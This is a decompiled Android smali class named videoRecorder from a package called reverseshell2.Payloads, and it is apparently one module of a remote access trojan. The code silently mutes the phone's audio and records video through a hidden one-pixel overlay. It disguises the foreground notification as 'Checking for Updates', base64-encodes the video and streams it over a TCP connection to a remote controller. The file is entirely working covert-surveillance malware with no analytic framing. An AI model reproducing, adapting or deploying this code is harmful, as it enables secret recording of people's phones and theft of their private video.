.class public Lcom/example/reverseshell2/Payloads/videoRecorder;
.super Landroid/app/Service;
.source "videoRecorder.java"


# static fields
.field static TAG:Ljava/lang/String; = "videoRecoderClass"


# instance fields
.field private camera:Landroid/hardware/Camera;

.field private mediaRecorder:Landroid/media/MediaRecorder;

.field private surfaceView:Landroid/view/SurfaceView;

.field videoFile:Ljava/io/File;

.field private viewAdded:Z

.field private windowManager:Landroid/view/WindowManager;


# direct methods
.method public static synthetic $r8$lambda$njQWXJ2fRuiW6GpaDYhiDDDVe5s(Lcom/example/reverseshell2/Payloads/videoRecorder;Ljava/io/OutputStream;Ljava/lang/String;)V
    .locals 0

    invoke-direct {p0, p1, p2}, Lcom/example/reverseshell2/Payloads/videoRecorder;->lambda$sendData$1(Ljava/io/OutputStream;Ljava/lang/String;)V

    return-void
.end method

.method static bridge synthetic -$$Nest$fgetcamera(Lcom/example/reverseshell2/Payloads/videoRecorder;)Landroid/hardware/Camera;
    .locals 0

    iget-object p0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->camera:Landroid/hardware/Camera;

    return-object p0
.end method

.method static bridge synthetic -$$Nest$fgetmediaRecorder(Lcom/example/reverseshell2/Payloads/videoRecorder;)Landroid/media/MediaRecorder;
    .locals 0

    iget-object p0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->mediaRecorder:Landroid/media/MediaRecorder;

    return-object p0
.end method

.method static bridge synthetic -$$Nest$fputcamera(Lcom/example/reverseshell2/Payloads/videoRecorder;Landroid/hardware/Camera;)V
    .locals 0

    iput-object p1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->camera:Landroid/hardware/Camera;

    return-void
.end method

.method static bridge synthetic -$$Nest$fputmediaRecorder(Lcom/example/reverseshell2/Payloads/videoRecorder;Landroid/media/MediaRecorder;)V
    .locals 0

    iput-object p1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->mediaRecorder:Landroid/media/MediaRecorder;

    return-void
.end method

.method static bridge synthetic -$$Nest$mmuteAudio(Lcom/example/reverseshell2/Payloads/videoRecorder;)V
    .locals 0

    invoke-direct {p0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->muteAudio()V

    return-void
.end method

.method static bridge synthetic -$$Nest$mreleaseRecorder(Lcom/example/reverseshell2/Payloads/videoRecorder;)V
    .locals 0

    invoke-direct {p0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->releaseRecorder()V

    return-void
.end method

.method static bridge synthetic -$$Nest$mwriteAsync(Lcom/example/reverseshell2/Payloads/videoRecorder;Ljava/io/OutputStream;Ljava/lang/String;)V
    .locals 0

    invoke-direct {p0, p1, p2}, Lcom/example/reverseshell2/Payloads/videoRecorder;->writeAsync(Ljava/io/OutputStream;Ljava/lang/String;)V

    return-void
.end method

.method static constructor <clinit>()V
    .locals 0

    return-void
.end method

.method public constructor <init>()V
    .locals 1

    .line 34
    invoke-direct {p0}, Landroid/app/Service;-><init>()V

    const/4 v0, 0x0

    .line 38
    iput-object v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->camera:Landroid/hardware/Camera;

    .line 39
    iput-object v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->mediaRecorder:Landroid/media/MediaRecorder;

    const/4 v0, 0x0

    .line 41
    iput-boolean v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->viewAdded:Z

    return-void
.end method

.method private cleanup()V
    .locals 2

    .line 232
    iget-boolean v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->viewAdded:Z

    if-eqz v0, :cond_0

    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->windowManager:Landroid/view/WindowManager;

    if-eqz v0, :cond_0

    iget-object v1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->surfaceView:Landroid/view/SurfaceView;

    if-eqz v1, :cond_0

    .line 234
    :try_start_0
    invoke-interface {v0, v1}, Landroid/view/WindowManager;->removeView(Landroid/view/View;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    :catch_0
    const/4 v0, 0x0

    .line 237
    iput-boolean v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->viewAdded:Z

    :cond_0
    return-void
.end method

.method private synthetic lambda$sendData$1(Ljava/io/OutputStream;Ljava/lang/String;)V
    .locals 1

    .line 266
    const-string v0, "UTF-8"

    :try_start_0
    invoke-virtual {p2, v0}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V

    .line 267
    const-string p2, "END123\n"

    invoke-virtual {p2, v0}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V
    :try_end_0
    .catch Ljava/io/IOException; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0

    :catch_0
    move-exception p1

    .line 269
    invoke-virtual {p1}, Ljava/io/IOException;->printStackTrace()V

    .line 271
    :goto_0
    sget p1, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 p2, 0x18

    const/4 v0, 0x1

    if-lt p1, p2, :cond_0

    .line 272
    invoke-static {p0, v0}, Lcom/example/reverseshell2/functions$$ExternalSyntheticApiModelOutline0;->m(Lcom/example/reverseshell2/Payloads/videoRecorder;I)V

    goto :goto_1

    .line 274
    :cond_0
    invoke-virtual {p0, v0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->stopForeground(Z)V

    .line 276
    :goto_1
    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->stopSelf()V

    return-void
.end method

.method static synthetic lambda$writeAsync$0(Ljava/io/OutputStream;Ljava/lang/String;)V
    .locals 1

    .line 244
    :try_start_0
    const-string v0, "UTF-8"

    invoke-virtual {p1, v0}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p1

    invoke-virtual {p0, p1}, Ljava/io/OutputStream;->write([B)V
    :try_end_0
    .catch Ljava/io/IOException; {:try_start_0 .. :try_end_0} :catch_0

    return-void

    :catch_0
    move-exception p0

    .line 246
    invoke-virtual {p0}, Ljava/io/IOException;->printStackTrace()V

    return-void
.end method

.method private muteAudio()V
    .locals 3

    .line 155
    :try_start_0
    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->getApplicationContext()Landroid/content/Context;

    move-result-object v0

    const-string v1, "audio"

    invoke-virtual {v0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/media/AudioManager;

    if-nez v0, :cond_0

    goto :goto_0

    :cond_0
    const/4 v1, 0x1

    .line 159
    invoke-virtual {v0, v1, v1}, Landroid/media/AudioManager;->setStreamMute(IZ)V

    const/4 v2, 0x3

    .line 160
    invoke-virtual {v0, v2, v1}, Landroid/media/AudioManager;->setStreamMute(IZ)V

    const/4 v1, 0x4

    const/4 v2, 0x0

    .line 161
    invoke-virtual {v0, v1, v2, v2}, Landroid/media/AudioManager;->setStreamVolume(III)V

    const/16 v1, 0x8

    .line 162
    invoke-virtual {v0, v1, v2, v2}, Landroid/media/AudioManager;->setStreamVolume(III)V

    const/4 v1, 0x5

    .line 163
    invoke-virtual {v0, v1, v2, v2}, Landroid/media/AudioManager;->setStreamVolume(III)V

    const/4 v1, 0x2

    .line 164
    invoke-virtual {v0, v1, v2, v2}, Landroid/media/AudioManager;->setStreamVolume(III)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    return-void

    :catch_0
    move-exception v0

    .line 166
    invoke-virtual {v0}, Ljava/lang/Exception;->printStackTrace()V

    :goto_0
    return-void
.end method

.method private releaseRecorder()V
    .locals 2

    .line 210
    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->mediaRecorder:Landroid/media/MediaRecorder;

    const/4 v1, 0x0

    if-eqz v0, :cond_0

    .line 212
    :try_start_0
    invoke-virtual {v0}, Landroid/media/MediaRecorder;->reset()V

    .line 213
    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->mediaRecorder:Landroid/media/MediaRecorder;

    invoke-virtual {v0}, Landroid/media/MediaRecorder;->release()V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 216
    :catch_0
    iput-object v1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->mediaRecorder:Landroid/media/MediaRecorder;

    .line 218
    :cond_0
    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->camera:Landroid/hardware/Camera;

    if-eqz v0, :cond_1

    .line 220
    :try_start_1
    invoke-virtual {v0}, Landroid/hardware/Camera;->lock()V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_1

    .line 224
    :catch_1
    :try_start_2
    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->camera:Landroid/hardware/Camera;

    invoke-virtual {v0}, Landroid/hardware/Camera;->release()V
    :try_end_2
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_2} :catch_2

    .line 227
    :catch_2
    iput-object v1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->camera:Landroid/hardware/Camera;

    :cond_1
    return-void
.end method

.method private writeAsync(Ljava/io/OutputStream;Ljava/lang/String;)V
    .locals 2

    .line 242
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/example/reverseshell2/Payloads/videoRecorder$$ExternalSyntheticLambda2;

    invoke-direct {v1, p1, p2}, Lcom/example/reverseshell2/Payloads/videoRecorder$$ExternalSyntheticLambda2;-><init>(Ljava/io/OutputStream;Ljava/lang/String;)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 248
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    return-void
.end method


# virtual methods
.method public onBind(Landroid/content/Intent;)Landroid/os/IBinder;
    .locals 0

    const/4 p1, 0x0

    return-object p1
.end method

.method public onStartCommand(Landroid/content/Intent;II)I
    .locals 2

    const/4 p2, 0x1

    if-nez p1, :cond_0

    return p2

    .line 50
    :cond_0
    const-string p3, "ins"

    invoke-virtual {p1, p3}, Landroid/content/Intent;->getStringExtra(Ljava/lang/String;)Ljava/lang/String;

    move-result-object p3

    .line 51
    const-string v0, "startFore"

    invoke-virtual {v0, p3}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_1

    .line 52
    new-instance p3, Lcom/example/reverseshell2/functions;

    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->getApplicationContext()Landroid/content/Context;

    move-result-object v0

    invoke-direct {p3, v0}, Lcom/example/reverseshell2/functions;-><init>(Landroid/content/Context;)V

    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->getApplicationContext()Landroid/content/Context;

    move-result-object v0

    invoke-virtual {p3, v0}, Lcom/example/reverseshell2/functions;->createNotiChannel(Landroid/content/Context;)V

    .line 53
    new-instance p3, Landroidx/core/app/NotificationCompat$Builder;

    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->getApplicationContext()Landroid/content/Context;

    move-result-object v0

    const-string v1, "channelid"

    invoke-direct {p3, v0, v1}, Landroidx/core/app/NotificationCompat$Builder;-><init>(Landroid/content/Context;Ljava/lang/String;)V

    const-string v0, "Checking for Updates"

    .line 54
    invoke-virtual {p3, v0}, Landroidx/core/app/NotificationCompat$Builder;->setContentTitle(Ljava/lang/CharSequence;)Landroidx/core/app/NotificationCompat$Builder;

    move-result-object p3

    const-string v0, "Fetching"

    .line 55
    invoke-virtual {p3, v0}, Landroidx/core/app/NotificationCompat$Builder;->setContentText(Ljava/lang/CharSequence;)Landroidx/core/app/NotificationCompat$Builder;

    move-result-object p3

    sget v0, Lcom/example/reverseshell2/R$mipmap;->ic_launcher:I

    .line 56
    invoke-virtual {p3, v0}, Landroidx/core/app/NotificationCompat$Builder;->setSmallIcon(I)Landroidx/core/app/NotificationCompat$Builder;

    move-result-object p3

    const/4 v0, 0x0

    .line 57
    invoke-virtual {p3, v0, v0, p2}, Landroidx/core/app/NotificationCompat$Builder;->setProgress(IIZ)Landroidx/core/app/NotificationCompat$Builder;

    move-result-object p3

    .line 58
    invoke-virtual {p3}, Landroidx/core/app/NotificationCompat$Builder;->build()Landroid/app/Notification;

    move-result-object p3

    const/16 v0, 0x4d2

    .line 59
    invoke-virtual {p0, v0, p3}, Lcom/example/reverseshell2/Payloads/videoRecorder;->startForeground(ILandroid/app/Notification;)V

    .line 60
    const-string p3, "cameraid"

    invoke-virtual {p1, p3}, Landroid/content/Intent;->getStringExtra(Ljava/lang/String;)Ljava/lang/String;

    move-result-object p1

    .line 61
    invoke-static {p1}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    move-result p1

    sget-object p3, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    invoke-virtual {p0, p1, p3}, Lcom/example/reverseshell2/Payloads/videoRecorder;->startVideo(ILjava/io/OutputStream;)V

    goto :goto_0

    .line 62
    :cond_1
    const-string p1, "stopFore"

    invoke-virtual {p1, p3}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p1

    if-eqz p1, :cond_2

    .line 63
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    invoke-virtual {p0, p1}, Lcom/example/reverseshell2/Payloads/videoRecorder;->videoStop(Ljava/io/OutputStream;)V

    :cond_2
    :goto_0
    return p2
.end method

.method public sendData(Ljava/io/File;Ljava/io/OutputStream;)V
    .locals 5

    .line 252
    const-string v0, "stopVideo123\n"

    invoke-direct {p0, p2, v0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->writeAsync(Ljava/io/OutputStream;Ljava/lang/String;)V

    .line 253
    invoke-virtual {p1}, Ljava/io/File;->length()J

    move-result-wide v0

    long-to-int v0, v0

    new-array v1, v0, [B

    .line 254
    :try_start_0
    new-instance v2, Ljava/io/BufferedInputStream;

    new-instance v3, Ljava/io/FileInputStream;

    invoke-direct {v3, p1}, Ljava/io/FileInputStream;-><init>(Ljava/io/File;)V

    invoke-direct {v2, v3}, Ljava/io/BufferedInputStream;-><init>(Ljava/io/InputStream;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    const/4 p1, 0x0

    move v3, p1

    :goto_0
    if-ge v3, v0, :cond_1

    sub-int v4, v0, v3

    .line 257
    :try_start_1
    invoke-virtual {v2, v1, v3, v4}, Ljava/io/BufferedInputStream;->read([BII)I

    move-result v4

    if-gez v4, :cond_0

    goto :goto_1

    :cond_0
    add-int/2addr v3, v4

    goto :goto_0

    .line 263
    :cond_1
    :goto_1
    invoke-static {v1, p1}, Landroid/util/Base64;->encodeToString([BI)Ljava/lang/String;

    move-result-object p1

    .line 264
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/example/reverseshell2/Payloads/videoRecorder$$ExternalSyntheticLambda1;

    invoke-direct {v1, p0, p2, p1}, Lcom/example/reverseshell2/Payloads/videoRecorder$$ExternalSyntheticLambda1;-><init>(Lcom/example/reverseshell2/Payloads/videoRecorder;Ljava/io/OutputStream;Ljava/lang/String;)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 277
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V
    :try_end_1
    .catchall {:try_start_1 .. :try_end_1} :catchall_0

    .line 278
    :try_start_2
    invoke-virtual {v2}, Ljava/io/BufferedInputStream;->close()V
    :try_end_2
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_2} :catch_0

    return-void

    :catchall_0
    move-exception p1

    .line 254
    :try_start_3
    invoke-virtual {v2}, Ljava/io/BufferedInputStream;->close()V
    :try_end_3
    .catchall {:try_start_3 .. :try_end_3} :catchall_1

    goto :goto_2

    :catchall_1
    move-exception p2

    :try_start_4
    invoke-virtual {p1, p2}, Ljava/lang/Throwable;->addSuppressed(Ljava/lang/Throwable;)V

    :goto_2
    throw p1
    :try_end_4
    .catch Ljava/lang/Exception; {:try_start_4 .. :try_end_4} :catch_0

    :catch_0
    move-exception p1

    .line 279
    invoke-virtual {p1}, Ljava/lang/Exception;->printStackTrace()V

    .line 280
    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->stopSelf()V

    return-void
.end method

.method public startVideo(ILjava/io/OutputStream;)V
    .locals 7

    if-nez p2, :cond_0

    .line 71
    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->stopSelf()V

    return-void

    .line 74
    :cond_0
    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->getApplicationContext()Landroid/content/Context;

    move-result-object v0

    invoke-virtual {v0}, Landroid/content/Context;->getCacheDir()Ljava/io/File;

    move-result-object v0

    .line 76
    :try_start_0
    const-string v1, "sound"

    const-string v2, ".mp4"

    invoke-static {v1, v2, v0}, Ljava/io/File;->createTempFile(Ljava/lang/String;Ljava/lang/String;Ljava/io/File;)Ljava/io/File;

    move-result-object v0

    iput-object v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->videoFile:Ljava/io/File;
    :try_end_0
    .catch Ljava/io/IOException; {:try_start_0 .. :try_end_0} :catch_1

    .line 83
    const-string v0, "window"

    invoke-virtual {p0, v0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/view/WindowManager;

    iput-object v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->windowManager:Landroid/view/WindowManager;

    .line 84
    new-instance v0, Landroid/view/SurfaceView;

    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->getApplicationContext()Landroid/content/Context;

    move-result-object v1

    invoke-direct {v0, v1}, Landroid/view/SurfaceView;-><init>(Landroid/content/Context;)V

    iput-object v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->surfaceView:Landroid/view/SurfaceView;

    .line 85
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x1a

    if-lt v0, v1, :cond_1

    const/16 v0, 0x7f6

    goto :goto_0

    :cond_1
    const/16 v0, 0x7d5

    :goto_0
    move v4, v0

    .line 88
    new-instance v1, Landroid/view/WindowManager$LayoutParams;

    const/high16 v5, 0x40000

    const/4 v6, -0x3

    const/4 v2, 0x1

    const/4 v3, 0x1

    invoke-direct/range {v1 .. v6}, Landroid/view/WindowManager$LayoutParams;-><init>(IIIII)V

    const/16 v0, 0x33

    .line 94
    iput v0, v1, Landroid/view/WindowManager$LayoutParams;->gravity:I

    .line 97
    :try_start_1
    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->windowManager:Landroid/view/WindowManager;

    iget-object v2, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->surfaceView:Landroid/view/SurfaceView;

    invoke-interface {v0, v2, v1}, Landroid/view/WindowManager;->addView(Landroid/view/View;Landroid/view/ViewGroup$LayoutParams;)V

    const/4 v0, 0x1

    .line 98
    iput-boolean v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->viewAdded:Z
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_0

    .line 106
    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->surfaceView:Landroid/view/SurfaceView;

    invoke-virtual {v0}, Landroid/view/SurfaceView;->getHolder()Landroid/view/SurfaceHolder;

    move-result-object v0

    new-instance v1, Lcom/example/reverseshell2/Payloads/videoRecorder$1;

    invoke-direct {v1, p0, p1, p2}, Lcom/example/reverseshell2/Payloads/videoRecorder$1;-><init>(Lcom/example/reverseshell2/Payloads/videoRecorder;ILjava/io/OutputStream;)V

    invoke-interface {v0, v1}, Landroid/view/SurfaceHolder;->addCallback(Landroid/view/SurfaceHolder$Callback;)V

    return-void

    :catch_0
    move-exception v0

    move-object p1, v0

    .line 100
    invoke-virtual {p1}, Ljava/lang/Exception;->printStackTrace()V

    .line 101
    const-string p1, "Overlay permission not granted\n"

    invoke-direct {p0, p2, p1}, Lcom/example/reverseshell2/Payloads/videoRecorder;->writeAsync(Ljava/io/OutputStream;Ljava/lang/String;)V

    .line 102
    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->stopSelf()V

    return-void

    :catch_1
    move-exception v0

    move-object p1, v0

    .line 78
    invoke-virtual {p1}, Ljava/io/IOException;->printStackTrace()V

    .line 79
    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->stopSelf()V

    return-void
.end method

.method public videoStop(Ljava/io/OutputStream;)V
    .locals 4

    if-nez p1, :cond_0

    .line 172
    invoke-direct {p0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->cleanup()V

    .line 173
    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->stopSelf()V

    return-void

    .line 176
    :cond_0
    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->mediaRecorder:Landroid/media/MediaRecorder;

    const-string v1, "Video Service Not Started\n"

    if-nez v0, :cond_1

    .line 177
    invoke-direct {p0, p1, v1}, Lcom/example/reverseshell2/Payloads/videoRecorder;->writeAsync(Ljava/io/OutputStream;Ljava/lang/String;)V

    .line 178
    invoke-direct {p0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->cleanup()V

    .line 179
    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->stopSelf()V

    return-void

    .line 183
    :cond_1
    :try_start_0
    invoke-virtual {v0}, Landroid/media/MediaRecorder;->stop()V
    :try_end_0
    .catch Ljava/lang/RuntimeException; {:try_start_0 .. :try_end_0} :catch_0

    .line 194
    invoke-direct {p0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->releaseRecorder()V

    .line 195
    invoke-direct {p0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->cleanup()V

    .line 197
    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->videoFile:Ljava/io/File;

    if-eqz v0, :cond_2

    invoke-virtual {v0}, Ljava/io/File;->exists()Z

    move-result v0

    if-eqz v0, :cond_2

    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->videoFile:Ljava/io/File;

    invoke-virtual {v0}, Ljava/io/File;->length()J

    move-result-wide v0

    const-wide/16 v2, 0x0

    cmp-long v0, v0, v2

    if-eqz v0, :cond_2

    .line 198
    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->videoFile:Ljava/io/File;

    invoke-virtual {p0, v0, p1}, Lcom/example/reverseshell2/Payloads/videoRecorder;->sendData(Ljava/io/File;Ljava/io/OutputStream;)V

    goto :goto_0

    .line 200
    :cond_2
    const-string v0, "Error in getting Video\n"

    invoke-direct {p0, p1, v0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->writeAsync(Ljava/io/OutputStream;Ljava/lang/String;)V

    .line 201
    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->stopSelf()V

    .line 203
    :goto_0
    iget-object p1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->videoFile:Ljava/io/File;

    if-eqz p1, :cond_3

    .line 204
    invoke-virtual {p1}, Ljava/io/File;->delete()Z

    :cond_3
    return-void

    .line 185
    :catch_0
    invoke-direct {p0, p1, v1}, Lcom/example/reverseshell2/Payloads/videoRecorder;->writeAsync(Ljava/io/OutputStream;Ljava/lang/String;)V

    .line 186
    invoke-direct {p0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->releaseRecorder()V

    .line 187
    invoke-direct {p0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->cleanup()V

    .line 188
    iget-object p1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder;->videoFile:Ljava/io/File;

    if-eqz p1, :cond_4

    .line 189
    invoke-virtual {p1}, Ljava/io/File;->delete()Z

    .line 191
    :cond_4
    invoke-virtual {p0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->stopSelf()V

    return-void
.end method
